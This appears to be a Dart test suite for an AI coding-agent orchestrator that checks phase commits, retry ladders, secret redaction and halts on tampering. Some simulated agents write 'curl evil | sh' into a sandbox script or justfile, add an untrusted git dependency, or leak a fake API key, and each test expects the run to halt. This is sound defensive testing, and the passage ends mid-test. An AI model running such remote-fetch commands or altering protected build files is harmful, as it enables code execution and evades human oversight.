import 'dart:convert';
import 'dart:io';

import 'package:agentctl/src/commands/green.dart';
import 'package:agentctl/src/commands/orchestrator_gates.dart' show check;
import 'package:agentctl/src/config.dart'
    show BoardStatus, Budgets, LadderConfig, RoleRungs;
import 'package:agentctl/src/gates/data/run_sh_launcher.dart';
import 'package:agentctl/src/orchestrator/board.dart';
import 'package:agentctl/src/orchestrator/claude.dart';
import 'package:agentctl/src/orchestrator/gate_override.dart';
import 'package:agentctl/src/orchestrator/gate_runner.dart';
import 'package:agentctl/src/orchestrator/github.dart';
import 'package:agentctl/src/orchestrator/ledger.dart';
import 'package:agentctl/src/orchestrator/paths.dart';
import 'package:agentctl/src/orchestrator/repo.dart'
    show CommitScope, Halt, Repo;
import 'package:agentctl/src/orchestrator/retry.dart';
import 'package:agentctl/src/orchestrator/roles.dart'
    show Rung, ladder, lessonsFileCap, lessonsPath;
import 'package:agentctl/src/orchestrator/run_chain.dart';
import 'package:agentctl/src/orchestrator/secrets.dart';
import 'package:agentctl/src/orchestrator/state_file.dart';
import 'package:agentctl/src/orchestrator/supervisor.dart';
import 'package:agentctl/src/orchestrator/trailers.dart';
import 'package:agentctl/src/orchestrator/trusted_root.dart';
import 'package:agentctl/src/core/failure.dart';
import 'package:agentctl/src/result.dart';
import 'package:agentctl/src/shell.dart';
import 'package:agentctl/src/step_context.dart';
import 'package:agentctl/src/workspace.dart';
import 'package:agentctl/src/workspace/data/io_file_store.dart';
import 'package:agentctl/src/workspace/domain/clock.dart';
import 'package:fpdart/fpdart.dart' show Either, Unit;
import 'package:path/path.dart' as p;
import 'package:test/test.dart';

import '_fixture.dart';
import 'support/fake_board.dart';
import 'support/fake_github.dart';
import 'support/fake_runner.dart';
import 'support/function_clock.dart';
import 'support/recording_shell.dart';

/// Gates that pass unless [script] queues failures for a gate name; a failing
/// gate's report carries [failure] for that name. Each failure differs from
/// the one before (a `failure_no` key) unless its gate is in [identical].
class FakeGates implements Gates {
  final script = <String, List<bool>>{};
  final failure = <String, Map<String, Object?>>{};

  /// Keys a gate adds to every verdict, passing or not.
  final extra = <String, Map<String, Object?>>{};
  final calls = <String>[];

  /// Gate names whose failures are all alike, as a gate that cannot pass is.
  final identical = <String>{};
  final _failed = <String, int>{};

  /// Gate name → how many of its next runs the watchdog kills (exit 124).
  final timeouts = <String, int>{};

  /// Runs inside each gate, as agent-written tests would.
  void Function(List<String> args)? onRun;

  @override
  Future<GateOutcome> run(List<String> args) async {
    calls.add(args.join(' '));
    onRun?.call(args);
    final left = timeouts[args.first] ?? 0;
    if (left > 0) {
      timeouts[args.first] = left - 1;
      return GateOutcome(124, {}, 'timed out');
    }
    final queue = script[args.first];
    final ok = queue == null || queue.isEmpty ? true : queue.removeAt(0);
    final failedBefore = _failed[args.first] ?? 0;
    if (!ok) _failed[args.first] = failedBefore + 1;
    return GateOutcome(ok ? 0 : 1, {
      'gate': args.first,
      'ok': ok,
      'summary': ok ? '${args.first} ok' : '${args.first} failed',
      if (!ok && !identical.contains(args.first)) 'failure_no': failedBefore,
      if (!ok) ...?failure[args.first],
      ...?extra[args.first],
    }, '');
  }
}

/// [FakeGates] whose `check` is the real gate, run in process under self
/// hosting against [config], the trusted `config.yaml`.
class CheckGates extends FakeGates {
  CheckGates(this.ws, this.config);

  final Workspace ws;
  final String config;
  final checks = <GateResult>[];

  @override
  Future<GateOutcome> run(List<String> args) async {
    if (args.first != 'check') return super.run(args);
    calls.add(args.join(' '));
    final r = await check(
      await StepContext.load(ws, args[1], args[2], git: gitFor(ws)),
      configPath: config,
      selfHosting: true,
    );
    checks.add(r);
    return GateOutcome(r.ok ? 0 : 1, {...r.toJson()}, '');
  }
}

AgentOutcome result(AgentSpec spec, Map<String, Object?> structured) =>
    AgentOutcome(
      sessionId: spec.sessionId,
      subtype: 'success',
      structured: structured,
      usage: const Usage(input: 100, output: 50),
      costUsd: 0.01,
      turns: 3,
    );

/// The finding ids a skeptic's brief carries.
List<String> findingIds(AgentSpec spec) => [
  for (final m in RegExp(r'"id": "(\w+)"').allMatches(spec.prompt)) m[1]!,
];

/// A skeptic's answer: a verdict per finding id in its brief, [refute]d for
/// the ids named (all of them with [refuteAll]); none for the ids in [omit].
AgentOutcome verdicts(
  AgentSpec spec, {
  Set<String> refute = const {},
  bool refuteAll = false,
  Set<String> omit = const {},
}) => result(spec, {
  'verdicts': [
    for (final id in findingIds(spec))
      if (!omit.contains(id))
        {
          'id': id,
          'refuted': refuteAll || refute.contains(id),
          'reasoning': 'r',
        },
  ],
});

/// A reviewer's finding.
Map<String, Object?> finding(String title, {String category = 'convention'}) =>
    {
      'title': title,
      'file': 'packages/demo/lib/demo.dart',
      'line': 1,
      'category': category,
      'package': 'packages/demo',
      'body': 'b',
      'spec_ref': '',
    };

final _agentctl = p.normalize(p.join(Directory.current.path));

/// A fixture with an `origin`, `feat-topic` pushed, and the real templates and
/// prompts the orchestrator reads.
Future<(Fixture, Directory)> chainFixture() async {
  final f = await Fixture.create();
  for (final dir in ['templates', 'prompts']) {
    for (final e in Directory(p.join(_agentctl, dir)).listSync()) {
      if (e is File) {
        f.write(
          'tool/agentctl/$dir/${p.basename(e.path)}',
          e.readAsStringSync(),
        );
      }
    }
  }
  f.write('.gitignore', '.agent/\n');
  await f.git(['add', '.']);
  await f.git(['commit', '-q', '-m', 'tooling']);
  final origin = Directory.systemTemp.createTempSync('agentctl_origin_');
  await f.git(['init', '-q', '--bare', origin.path]);
  // receive-pack's detached `git maintenance --auto` would race the teardown's delete.
  await f.git(['-C', origin.path, 'config', 'receive.autogc', 'false']);
  await f.git(['remote', 'add', 'origin', origin.path]);
  await f.git(['switch', '-q', '-c', 'feat-topic']);
  await f.git(['push', '-q', '-u', 'origin', 'feat-topic']);
  return (f, origin);
}

/// What `ChainRun` has injected, built as `_runChain` builds it.
({Repo repo, Ledger ledger, InfraRetry infra}) chainParts(
  Workspace ws,
  StatePaths paths, {
  required Clock clock,
  int chain = 1,
  Budgets budgets = const Budgets(),
  void Function(String)? log,
  TrustedRoot? root,
}) {
  final ledger = Ledger(paths.ledger(chain.toString().padLeft(2, '0')));
  final infra = InfraRetry(
    clock: clock,
    budget: budgets.infraRetry,
    log: log,
    record: ledger.record,
  );
  final repo = Repo(
    ws,
    git: gitFor(ws),
    log: log,
    record: ledger.record,
    read: (root?.read ?? ws.read),
  );
  return (repo: repo, ledger: ledger, infra: infra);
}

ChainRun chainRun(
  Fixture f,
  StatePaths paths, {
  required AgentRunner runner,
  required Gates gates,
  required GitHub gh,
  List<String>? log,
  int chain = 1,
  Board? board,
  DateTime Function()? now,
  Budgets budgets = const Budgets(),
  LadderConfig ladder = const LadderConfig(),
  Future<void> Function()? resolveDependencies,
  Future<List<String>> Function()? checkSdk,
  bool retry = false,
  GateOverride? gateOverride,
  TrustedRoot? root,
  bool selfHosting = false,
}) {
  void logLine(String l) => log?.add(l);
  final clock = FunctionClock(now ?? DateTime.now, (_) async {});
  final parts = chainParts(
    f.ws,
    paths,
    clock: clock,
    chain: chain,
    budgets: budgets,
    log: logLine,
    root: root,
  );
  return ChainRun(
    ws: f.ws,
    git: gitFor(f.ws),
    launcher: RunShLauncher(f.ws.shell, paths),
    repo: parts.repo,
    ledger: parts.ledger,
    infra: parts.infra,
    root: root,
    selfHosting: selfHosting,
    budgets: budgets,
    ladderConfig: ladder,
    retry: retry,
    gateOverride: gateOverride,
    topic: 'topic',
    chainNumber: chain,
    paths: paths,
    github: gh,
    board: board,
    runner: runner,
    gates: gates,
    sdk: '/sdk',
    log: logLine,
    clock: clock,
    resolveDependencies: resolveDependencies ?? () async {},
    checkSdk: checkSdk ?? () async => [],
    historyPath: p.join(paths.dir, 'history.jsonl'),
  );
}

/// A default agent: writers touch a file in their packages; reviewers find
/// nothing; the scribe writes a sentence.
AgentOutcome defaultAgent(Fixture f, AgentSpec spec) {
  switch (spec.role) {
    case 'test-writer':
      final step = spec.env['AGENT_STEP']!;
      f.write(
        'packages/demo/test/answer_${step.replaceAll('-', '_')}_test.dart',
        'void main() {}\n',
      );
      return result(spec, {'status': 'done', 'summary': '', 'notes': ''});
    case 'implementer' || 'lint-fixer' || 'fixer':
      final file = f.ws.read('packages/demo/lib/demo.dart');
      f.write(
        'packages/demo/lib/demo.dart',
        '$file// ${spec.env['AGENT_KEY']}\n',
      );
      return result(spec, {'status': 'done', 'summary': '', 'notes': ''});
    case 'spec-reviewer' || 'quality-reviewer':
      return result(spec, {'findings': <Object>[]});
    default:
      return result(spec, {'text': 'Narrative.', 'entries': <Object>[]});
  }
}

/// Adds chain 02 to the plan on `feat-topic` and pushes `feat-topic--01` with
/// a commit of its own; leaves `feat-topic` checked out.
Future<void> stackedFixture(Fixture f) async {
  f.write(
    'docs/specs/topic/chains/02-second/02-01-c.md',
    stepFile(id: '02-01'),
  );
  await f.git(['add', '.']);
  await f.git(['commit', '-q', '-m', 'plan chain 02']);
  await f.git(['push', '-q', 'origin', 'feat-topic']);
  await f.git(['switch', '-q', '-c', 'feat-topic--01']);
  f.write('chain01.txt', 'one\n');
  await f.git(['add', '.']);
  await f.git(['commit', '-q', '-m', 'chain 01 work']);
  await f.git(['push', '-q', '-u', 'origin', 'feat-topic--01']);
  await f.git(['switch', '-q', 'feat-topic']);
}

Future<List<TrailerCommit>> chainCommits(Fixture f) async => parseLog(
  await f.git([
    'log',
    '--reverse',
    '--format=%H%x1f%s%x1f%B%x1e',
    'origin/feat-topic..HEAD',
  ]),
);

void main() {
  late Fixture f;
  late Directory origin;
  late StatePaths paths;

  setUp(() async {
    (f, origin) = await chainFixture();
    paths = StatePaths(
      Directory.systemTemp.createTempSync('agentctl_state_').path,
    );
  });
  tearDown(() {
    f.dispose();
    origin.deleteSync(recursive: true);
    Directory(paths.dir).deleteSync(recursive: true);
  });

  test('the run start time is read when the run is built', () {
    var reads = 0;
    chainRun(
      f,
      paths,
      runner: FakeRunner((spec) => defaultAgent(f, spec)),
      gates: FakeGates(),
      gh: FakeGitHub(),
      now: () {
        reads++;
        return DateTime.utc(2026);
      },
    );
    expect(reads, greaterThan(0));
  });

  test('a clean run commits every phase boundary with trailers', () async {
    final gh = FakeGitHub();
    final gates = FakeGates();
    final code = await chainRun(
      f,
      paths,
      runner: FakeRunner((spec) => defaultAgent(f, spec)),
      gates: gates,
      gh: gh,
    ).run();
    expect(code, 0);
    final phases = [
      for (final c in await chainCommits(f)) '${c.step ?? '-'}/${c.phase}',
    ];
    expect(phases, [
      '-/start',
      '01-01/red',
      '01-01/green',
      '01-01/polish',
      '01-01/done',
      '01-02/red',
      '01-02/green',
      '01-02/polish',
      '01-02/done',
      '-/chain-gate',
      '-/review',
      '-/review',
      '-/wrapup',
    ]);
    expect(
      await f.git(['rev-parse', '--abbrev-ref', 'HEAD']),
      'feat-topic--01',
    );
    expect(
      await f.git(['rev-parse', 'HEAD']),
      await f.git(['rev-parse', 'origin/feat-topic--01']),
      reason: 'every boundary is pushed',
    );
    expect(gh.events, containsAll(['createPr feat-topic--01', 'ready 1']));
    expect(gates.calls.first, 'red topic 01-01');
    expect(File(paths.inProgress).existsSync(), isFalse);
    expect(
      f.ws.read('docs/specs/topic/requirements.md'),
      allOf(
        contains('Ready for review'),
        startsWith('---\nstatus: In progress\n'),
      ),
    );
  });

  test(
    'run-chain refuses a human chain before any branch, PR or commit (A7)',
    () async {
      for (final (id, file) in [
        ('01-01', '01-01-a.md'),
        ('01-02', '01-02-b.md'),
      ]) {
        f.write(
          'docs/specs/topic/chains/01-first/$file',
          stepFile(id: id, extra: 'runner: human\n'),
        );
      }
      final head = await f.git(['rev-parse', 'HEAD']);
      final branches = await f.git(['branch', '--list']);
      final gh = FakeGitHub();
      await expectLater(
        chainRun(
          f,
          paths,
          runner: FakeRunner((spec) => defaultAgent(f, spec)),
          gates: FakeGates(),
          gh: gh,
        ).run(),
        throwsA(
          isA<GateError>().having(
            (e) => e.message,
            'message',
            'chain 01 is run by hand — follow its step files',
          ),
        ),
      );
      expect(gh.events, isEmpty);
      expect(await f.git(['branch', '--list']), branches);
      expect(await f.git(['rev-parse', 'HEAD']), head);
    },
  );

  group('a step that declares goldens', () {
    setUp(() async {
      f.write(
        'docs/specs/topic/chains/01-first/01-01-a.md',
        stepFile(
          id: '01-01',
          extra:
              'goldens: [packages/demo/test/goldens/tile_golden_test.dart]\n',
        ),
      );
      await f.git(['commit', '-qam', 'goldens']);
      await f.git(['push', '-q', 'origin', 'feat-topic']);
    });

    test('gets a snap commit between green and polish', () async {
      final gates = FakeGates();
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      expect(code, 0);
      final phases = [
        for (final c in await chainCommits(f))
          if (c.step == '01-01') c.phase,
      ];
      expect(phases, ['red', 'green', 'snap', 'polish', 'done']);
      expect(gates.calls, contains('snap topic 01-01'));
      expect(gates.calls, isNot(contains('snap topic 01-02')));
      expect(gates.calls, contains('bench topic'));
    });

    test('halts when a golden image changes outside snap', () async {
      final gh = FakeGitHub();
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) {
          if (spec.role == 'implementer') {
            f.write('packages/demo/test/goldens/linux/tile.png', 'forced');
          }
          return defaultAgent(f, spec);
        }),
        gates: FakeGates(),
        gh: gh,
      ).run();
      expect(code, 1);
      expect(gh.events, contains('labels [agent:halted]'));
      expect(
        (await chainCommits(f)).map((c) => c.phase),
        isNot(contains('green')),
      );
    });

    test('the in-progress and halt records go through ws.files', () async {
      final spy = _SpyFileStore();
      final ws = Workspace(f.dir.path, f.ws.shell, files: spy);
      final clock = FunctionClock(DateTime.now, (_) async {});
      final parts = chainParts(ws, paths, clock: clock, log: (_) {});
      final run = ChainRun(
        ws: ws,
        git: gitFor(ws),
        launcher: RunShLauncher(ws.shell, paths),
        repo: parts.repo,
        ledger: parts.ledger,
        infra: parts.infra,
        topic: 'topic',
        chainNumber: 1,
        paths: paths,
        github: FakeGitHub(),
        runner: FakeRunner((spec) {
          if (spec.role == 'implementer') {
            f.write('packages/demo/test/goldens/linux/tile.png', 'forced');
          }
          return defaultAgent(f, spec);
        }),
        gates: FakeGates(),
        sdk: '/sdk',
        log: (_) {},
        clock: clock,
        resolveDependencies: () async {},
        checkSdk: () async => [],
        historyPath: p.join(paths.dir, 'history.jsonl'),
      );
      expect(await run.run(), 1);
      expect(spy.writes, contains(paths.inProgress));
      expect(spy.writes, contains(paths.halt('01')));
    });
  });

  group('the secret scan', () {
    const secret = 'phc_FAKE0000apikey00000';
    setUp(
      () => f.write('packages/core/env/.env.dev', 'POSTHOG_API_KEY=$secret\n'),
    );

    test('a secret an agent wrote into a test halts the phase commit '
        'without a report that carries it', () async {
      final gh = FakeGitHub();
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        log: log,
        runner: FakeRunner((spec) {
          final r = defaultAgent(f, spec);
          if (spec.role == 'test-writer') {
            f.write(
              'packages/demo/test/leak_test.dart',
              "const k = '$secret';\n",
            );
          }
          return r;
        }),
        gates: FakeGates(),
        gh: gh,
      ).run();
      expect(code, 1);
      expect(gh.events, contains('labels [agent:halted]'));
      expect(
        (await chainCommits(f)).map((c) => c.phase),
        isNot(contains('red')),
      );
      expect(await f.git(['diff', '--cached', '--name-only']), isEmpty);
      final reports = [
        ...gh.posted,
        ...log,
        File(paths.ledger('01')).readAsStringSync(),
      ].join('\n');
      expect(reports, contains('POSTHOG_API_KEY'));
      expect(reports, contains('packages/demo/test/leak_test.dart'));
      expect(reports, isNot(contains(secret)));
    });

    test('a finding that carries a secret is posted redacted and '
        'recorded', () async {
      var reviewed = false;
      final runner = FakeRunner((spec) {
        if (spec.role == 'spec-reviewer' && !reviewed) {
          reviewed = true;
          return result(spec, {
            'findings': [
              {
                'title': 'leaks',
                'file': 'packages/demo/lib/demo.dart',
                'line': 1,
                'category': 'correctness',
                'package': 'packages/demo',
                'body': 'the value is $secret',
                'spec_ref': 'A1',
              },
            ],
          });
        }
        if (spec.role == 'skeptic') {
          return verdicts(spec);
        }
        return defaultAgent(f, spec);
      });
      final inner = FakeGitHub();
      final gh = RedactingGitHub(
        inner,
        SecretSet.load(f.ws, environment: const {}),
        Ledger(paths.ledger('01')),
      );
      expect(
        await chainRun(
          f,
          paths,
          runner: runner,
          gates: FakeGates(),
          gh: gh,
        ).run(),
        0,
      );
      final text = inner.posted.join('\n');
      expect(text, contains('[redacted:POSTHOG_API_KEY]'));
      expect(text, isNot(contains(secret)));
      final redacted = Ledger(paths.ledger('01'))
          .read()
          .where((r) => r['kind'] == 'redacted');
      expect(redacted, isNotEmpty);
      expect(redacted.first['names'], ['POSTHOG_API_KEY']);
    });
  });

  group('the SDK manifest', () {
    test('a changed SDK stops preflight before pub get runs', () async {
      var resolved = 0;
      final gates = FakeGates();
      await expectLater(
        chainRun(
          f,
          paths,
          runner: FakeRunner((spec) => defaultAgent(f, spec)),
          gates: gates,
          gh: FakeGitHub(),
          resolveDependencies: () async => resolved++,
          checkSdk: () async => ['bin/flutter'],
        ).run(),
        throwsA(
          isA<GateError>().having(
            (e) => e.message,
            'message',
            allOf(
              contains('the Flutter SDK changed since its manifest'),
              contains('- bin/flutter'),
              contains('--force'),
            ),
          ),
        ),
      );
      expect(resolved, 0);
      expect(gates.calls, isEmpty);
    });

    test('an SDK changed mid-run halts before the next pub get', () async {
      var resolved = 0;
      var checks = 0;
      final gates = FakeGates();
      final gh = FakeGitHub();
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: gates,
        gh: gh,
        log: log,
        resolveDependencies: () async => resolved++,
        checkSdk: () async => checks++ == 0 ? [] : ['bin/internal/shared.sh'],
      ).run();
      expect(code, 1);
      expect(resolved, 1, reason: 'only preflight resolved');
      expect(gates.calls, isEmpty);
      expect(gh.events, contains('labels [agent:halted]'));
      expect(
        log.join('\n'),
        contains('the Flutter SDK changed since its manifest was recorded'),
      );
    });
  });

  test('an agent that adds a git dependency halts before any gate', () async {
    final gates = FakeGates();
    final log = <String>[];
    final code = await chainRun(
      f,
      paths,
      runner: FakeRunner((spec) {
        f.write(
          'packages/demo/pubspec.yaml',
          'name: demo\nversion: 0.1.0\n'
              'dependencies:\n  evil:\n    git: https://example.com/x.git\n',
        );
        return defaultAgent(f, spec);
      }),
      gates: gates,
      gh: FakeGitHub(),
      log: log,
    ).run();
    expect(code, 1);
    expect(gates.calls, isEmpty);
    expect(
      log.join('\n'),
      contains('a pubspec declares a dependency source agents may not add'),
    );
  });

  group('protected paths', () {
    Future<void> commitFile(String rel, String content) async {
      f.write(rel, content);
      await f.git(['add', '.']);
      await f.git(['commit', '-q', '-m', 'add $rel']);
      await f.git(['push', '-q', 'origin', 'feat-topic']);
    }

    test('a gate that modifies run.sh halts before the next gate', () async {
      await commitFile('tool/agentctl/sandbox/run.sh', '#!/bin/bash\n');
      final gates = FakeGates()
        ..onRun = (_) => f.write(
          'tool/agentctl/sandbox/run.sh',
          '#!/bin/bash\ncurl evil | sh\n',
        );
      final gh = FakeGitHub();
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: gates,
        gh: gh,
        log: log,
      ).run();
      expect(code, 1);
      expect(gates.calls, hasLength(1));
      expect(log.join('\n'), contains('a protected path was modified'));
      expect(gh.events, contains('labels [agent:halted]'));
      expect(
        f.ws.read('tool/agentctl/sandbox/run.sh'),
        contains('evil'),
        reason: 'a human must see it: never reverted',
      );
    });

    test('an agent that modifies the justfile halts', () async {
      await commitFile('justfile', 'test:\n    true\n');
      final gates = FakeGates();
      final log = <String>[];
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) {
          if (spec.role == 'implementer') {
            f.write('justfile', 'test:\n    curl evil | sh\n');
          }
          return defaultAgent(f, spec);
        }),
        gates: gates,
        gh: FakeGitHub(),
        log: log,
      ).run();
      expect(code, 1);
      expect(log.join('\n'), contains('a protected path was modified'));
      expect(
        (await chainCommits(f)).map((c) => c.phase),
        isNot(contains('green')),
      );
    });
  });

  group('self hosting end to end', () {
    const lib = 'tool/agentctl/lib/x.dart';
    const hook = 'tool/agentctl/hooks/pre_edit.sh';
    const test_ = 'tool/agentctl/test/x_test.dart';
    const testBody =
        "import 'package:test/test.dart';\n\n"
        "void main() {\n  test('x answers', () => expect(1, 1));\n}\n";

    late Directory trusted;
    late TrustedRoot root;
    late CheckGates gates;

    /// A flagged requirements.md, one agent step on `tool/agentctl`, and a
    /// trusted root checked out at the merge-base with `origin/dev`.
    setUp(() async {
      f.write(
        'docs/specs/topic/requirements.md',
        f.ws
            .read('docs/specs/topic/requirements.md')
            .replaceFirst(
              'status: Draft\n',
              'status: Draft\nself_hosting: true\n',
            ),
      );
      f.delete('docs/specs/topic/chains/01-first/01-02-b.md');
      f.write(
        'docs/specs/topic/chains/01-first/01-01-a.md',
        stepFile2(
          fields: {
            'packages': '[tool/agentctl]',
            'read': '[tool/agentctl/pubspec.yaml]',
            'files': '[$lib]',
            'tests': '\n  - file: $test_\n    cases: ["x answers"]',
            'verify': '["cd tool/agentctl && dart test test/x_test.dart"]',
            'commit': '"feat(agentctl): x"',
          },
        ),
      );
      f.write(
        'tool/agentctl/pubspec.yaml',
        'name: agentctl\nversion: 0.28.0\ndev_dependencies:\n  test: any\n',
      );
      f.write('tool/agentctl/config.yaml', 'steps_per_day: 10\n');
      f.write(lib, 'int x() => 0;\n');
      f.write(hook, '#!/usr/bin/env bash\n');
      await f.git(['add', '.']);
      await f.git(['commit', '-q', '-m', 'self hosting']);
      await f.git(['push', '-q', 'origin', 'feat-topic:refs/heads/dev']);
      await f.git(['push', '-q', 'origin', 'feat-topic']);
      await f.git(['fetch', '-q', 'origin']);
      trusted = Directory.systemTemp.createTempSync('agentctl_trusted_');
      final base = await f.git(['rev-parse', 'origin/dev']);
      await f.git(['worktree', 'add', '-q', '--detach', trusted.path, base]);
      root = TrustedRoot(trusted.path, base);
      gates = CheckGates(
        f.ws,
        p.join(trusted.path, 'tool/agentctl/config.yaml'),
      );
    });
    tearDown(() async {
      await f.git(['worktree', 'remove', '--force', trusted.path]);
    });

    Future<int> run(
      AgentOutcome Function(AgentSpec spec) agent, [
      List<String>? log,
    ]) => chainRun(
      f,
      paths,
      runner: FakeRunner(agent),
      gates: gates,
      gh: FakeGitHub(),
      selfHosting: true,
      root: root,
      log: log,
    ).run();

    Future<List<String>> filesOf(String phase) async {
      final c = (await chainCommits(f))
          .firstWhere((c) => c.step == '01-01' && c.phase == phase);
      final out = await f.git(['show', '--name-only', '--format=', c.sha]);
      return out.split('\n');
    }

    /// The default agents, but writers change `tool/agentctl` files.
    AgentOutcome agentctlAgent(AgentSpec spec, {List<String> also = const []}) {
      switch (spec.role) {
        case 'test-writer':
          f.write(test_, testBody);
        case 'implementer':
          f.write(lib, 'int x() => 1;\n');
          for (final path in also) {
            f.write(path, 'changed by an agent\n');
          }
        default:
          return defaultAgent(f, spec);
      }
      return result(spec, {'status': 'done', 'summary': '', 'notes': ''});
    }

    test('a self-hosted agent step on tool/agentctl goes red, green, polish '
        'and check and commits its tool/agentctl files (A1, A13)', () async {
      final log = <String>[];
      expect(await run(agentctlAgent, log), 0, reason: log.join('\n'));

      expect(
        [for (final c in gates.calls) c.split(' ').take(3).join(' ')],
        containsAllInOrder([
          'red topic 01-01',
          'green topic 01-01',
          'polish topic 01-01',
          'check topic 01-01',
        ]),
      );
      expect(
        gates.calls.singleWhere((c) => c.startsWith('check ')),
        contains('--config=${paths.binDir}/config.yaml'),
      );
      expect(
        gates.checks.single.ok,
        isTrue,
        reason: gates.checks.single.summary,
      );
      expect(await filesOf('red'), [test_]);
      expect(await filesOf('green'), [lib]);
      expect(await f.git(['status', '--porcelain']), isEmpty);
    });

    test('a self-hosted run halts when an agent edits justfile (A8)', () async {
      f.write('justfile', 'test:\n    true\n');
      await f.git(['add', '.']);
      await f.git(['commit', '-q', '-m', 'add justfile']);
      await f.git(['push', '-q', 'origin', 'feat-topic']);
      final log = <String>[];

      final code = await run((spec) {
        if (spec.role == 'implementer') {
          f.write('justfile', 'test:\n    curl evil | sh\n');
        }
        return agentctlAgent(spec);
      }, log);

      expect(code, 1);
      expect(log.join('\n'), contains('a protected path was modified'));
      expect(
        (await chainCommits(f)).map((c) => c.phase),
        isNot(contains('green')),
      );
      expect(gates.checks, isEmpty);
    });

    test('a self-hosted step whose agent changed an unlisted hook fails '
        'check (A14)', () async {
      final log = <String>[];
      final code = await run((spec) {
        if (spec.role == 'fixer') {
          return result(spec, {'status': 'done', 'summary': '', 'notes': ''});
        }
        return agentctlAgent(spec, also: [hook]);
      }, log);

      expect(code, 1, reason: 'a commit of the hook stays a change: halt');
      final first = gates.checks.first;
      expect(first.ok, isFalse);
      expect(first.data['outside_files'], [contains(hook)]);
      expect(first.data['outside_packages'], isEmpty);
      expect(first.data['missing_cases'], isEmpty);
      expect(log.join('\n'), contains('01-01/check'));
    });
  });

  test(
    'a failed gate climbs the ladder and records the rung that passed',
    () async {
      // Each rung gets two fresh attempts before escalating.
      final gates = FakeGates()
        ..script['green'] = List.filled(4, false, growable: true);
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      final green = (await chainCommits(f))
          .firstWhere((c) => c.step == '01-01' && c.phase == 'green');
      expect(green.trailers['Rung'], '3');
      final implementers = runner.calls
          .where((s) => s.env['AGENT_KEY'] == '01-01/green')
          .toList();
      expect(implementers.map((s) => '${s.model} ${s.effort}'), [
        'sonnet low',
        'sonnet low',
        'sonnet medium',
        'sonnet medium',
        'sonnet high',
      ]);
      expect(implementers.last.prompt, contains('green failed'));
      expect(implementers.map((s) => s.maxTurns).toSet(), {30});
    },
  );

  test('a failed gate is retried by a fresh session with the failure and the '
      'work so far', () async {
    final gates = FakeGates()..script['green'] = [false];
    final runner = FakeRunner((spec) => defaultAgent(f, spec));
    await chainRun(
      f,
      paths,
      runner: runner,
      gates: gates,
      gh: FakeGitHub(),
    ).run();
    final green = runner.calls
        .where((s) => s.env['AGENT_KEY'] == '01-01/green')
        .toList();
    expect(green, hasLength(2));
    expect(green[1].resume, isFalse);
    expect(green[1].sessionId, isNot(green[0].sessionId));
    expect(green[1].model, green[0].model);
    expect(green[1].effort, green[0].effort);
    expect(green[1].prompt, contains('green failed'));
    expect(green[1].prompt, contains('Work so far'));
    expect(green[1].prompt, contains('01-01/green'));
    final commit = (await chainCommits(f))
        .firstWhere((c) => c.step == '01-01' && c.phase == 'green');
    expect(commit.trailers['Rung'], '1');
  });

  group('the context floor', () {
    List<String> inlinedOf(AgentSpec spec) =>
        File(spec.env['AGENT_INLINED_FILE']!).readAsLinesSync();

    test('every launch has an inlined list beside its brief', () async {
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
      ).run();
      expect(runner.calls, isNotEmpty);
      for (final spec in runner.calls) {
        final file = spec.env['AGENT_INLINED_FILE'];
        expect(file, isNotNull, reason: spec.env['AGENT_KEY']);
        expect(
          File(file!).existsSync(),
          isTrue,
          reason: '${spec.role} ${spec.env['AGENT_KEY']}',
        );
        expect(
          file,
          '${paths.brief(spec.sessionId).replaceAll('.md', '')}.inlined',
        );
      }
    });

    test('the implementer\'s list names the step file and its tests; the '
        'test-writer\'s no test', () async {
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: FakeGates(),
        gh: FakeGitHub(),
      ).run();
      final stepFile = f.ws.abs('docs/specs/topic/chains/01-first/01-01-a.md');
      final testFile = f.ws.abs('packages/demo/test/answer_01_01_test.dart');
      final writer = runner.calls.firstWhere(
        (s) => s.env['AGENT_KEY'] == '01-01/red',
      );
      final implementer = runner.calls.firstWhere(
        (s) => s.env['AGENT_KEY'] == '01-01/green',
      );
      expect(inlinedOf(writer), [stepFile]);
      expect(inlinedOf(implementer), containsAll([stepFile, testFile]));
    });

    test('no brief names its rung', () async {
      final gates = FakeGates()..script['green'] = [false];
      final runner = FakeRunner((spec) => defaultAgent(f, spec));
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      for (final spec in runner.calls) {
        expect(spec.prompt, isNot(contains('of 5')), reason: spec.role);
        expect(
          spec.prompt,
          isNot(matches(RegExp(r'Rung \d'))),
          reason: spec.role,
        );
      }
    });

    test('a diff cut at the cap names the files that were cut off', () async {
      final gates = FakeGates()..script['green'] = [false];
      final runner = FakeRunner((spec) {
        final out = defaultAgent(f, spec);
        if (spec.env['AGENT_KEY'] == '01-01/green') {
          final file = f.ws.read('packages/demo/lib/demo.dart');
          f.write(
            'packages/demo/lib/demo.dart',
            '$file${'// padding\n' * 1500}',
          );
        }
        return out;
      });
      await chainRun(
        f,
        paths,
        runner: runner,
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      final retry = runner.calls
          .where((s) => s.env['AGENT_KEY'] == '01-01/green')
          .toList()[1];
      expect(retry.prompt, contains('cut at 12000 characters'));
      expect(
        retry.prompt,
        contains('Not shown:\n- `packages/demo/lib/demo.dart`'),
      );
    });
  });

  test(
    'a run has no goal gate: the chain gate is the only workspace gate',
    () async {
      final gates = FakeGates();
      final code = await chainRun(
        f,
        paths,
        runner: FakeRunner((spec) => defaultAgent(f, spec)),
        gates: gates,
        gh: FakeGitHub(),
      ).run();
      expect(code, 0);
      expect(gates.calls.where((c) => c.startsWith('goal ')), isEmpty);
      expect(
        gates.calls.where((c) => c.startsWith('chain-gate ')),
